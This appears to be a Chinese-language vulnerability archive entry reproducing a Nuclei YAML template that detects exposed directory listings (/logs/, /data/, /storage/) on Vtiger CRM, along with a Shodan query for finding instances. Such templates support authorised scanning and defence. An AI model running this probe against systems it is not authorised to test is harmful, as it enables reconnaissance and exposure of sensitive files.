---
title: 'vtigercrm-exposed-directory: Vtiger CRM - Exposed Directory'
cve: ''
severity: 低危
type: ''
vendor: ''
product: Vtiger CRM
published: '2025-11-21'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/files/vtigercrm-data-exposed.yaml
biupoc_url: https://poc.biu.life/ti/5w5vM15kYIHyR7LTwzSQkf9WQSyLwVaxY2eWKqdJIGU-UNG0xf_1nBgRUbO6SL5LQNxVBsWm5L1I20Ldfap3oiFRSGlN
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/files/vtigercrm-data-exposed.yaml
- https://pentest-tools.com/vulnerabilities-exploits/vtiger-crm-exposed-directory_28176
- https://github.com/EmreOvunc/Vtiger-CRM-Vulnerabilities
- https://nvd.nist.gov/vuln/detail/CVE-2020-19363
- https://vulners.com/nuclei/NUCLEI:CVE-2020-19363
- https://www.northit.co.uk/cve/2020/19363
---

# vtigercrm-exposed-directory: Vtiger CRM - Exposed Directory

> 数据来源：[BiuPoC](https://poc.biu.life/ti/5w5vM15kYIHyR7LTwzSQkf9WQSyLwVaxY2eWKqdJIGU-UNG0xf_1nBgRUbO6SL5LQNxVBsWm5L1I20Ldfap3oiFRSGlN) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：Vtiger CRM
- **收录日期**：2025-11-21
- **PoC 状态**：Public

## 描述

Detected a Vtiger CRM directory listing exposure that could have revealed sensitive files and internal application structure.

## PoC

```yaml
id: vtigercrm-exposed-directory
info:
  name: Vtiger CRM - Exposed Directory
  author: icarot
  severity: low
  description: |
    Detected a Vtiger CRM directory listing exposure that could have revealed sensitive files and internal application structure.
  reference:
    - https://github.com/vtiger-crm/vtigercrm
    - https://code.vtiger.com/vtiger/vtigercrm
  metadata:
    verified: true
    max-request: 3
    shodan-query: html:"Powered by vtiger CRM"
  tags: vtiger,exposure,vtiger-crm,vuln

flow: http(1) && http(2)

http:
  - raw:
      - |
        GET / HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'contains(body, "<title>vTiger")'
          - 'status_code == 200'
        condition: and
        internal: true

  - raw:
      - |
        GET {{exposed_path}} HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

    attack: pitchfork
    payloads:
      exposed_path:
        - /logs/
        - /data/
        - /storage/

    matchers-condition: and
    matchers:
      - type: dsl
        dsl:
          - 'contains(body, "<title>Index of")'
          - 'status_code == 200'
        condition: and
# digest: 4b0a00483046022100e511253a17a39b536ab9c013a7c5d709042b61bfb338bedc26785c75279b895a022100912efe4f2aa5709ea90e4abb398e8f790c2c662410f79efb91196fa169115e5a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_vtigercrm-exposed-directory-vtiger-crm-exposed-directory.yaml`](../../pocs/2025/2025_vtigercrm-exposed-directory-vtiger-crm-exposed-directory.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/files/vtigercrm-data-exposed.yaml
- https://pentest-tools.com/vulnerabilities-exploits/vtiger-crm-exposed-directory_28176
- https://github.com/EmreOvunc/Vtiger-CRM-Vulnerabilities
- https://nvd.nist.gov/vuln/detail/CVE-2020-19363
- https://vulners.com/nuclei/NUCLEI:CVE-2020-19363
- https://www.northit.co.uk/cve/2020/19363
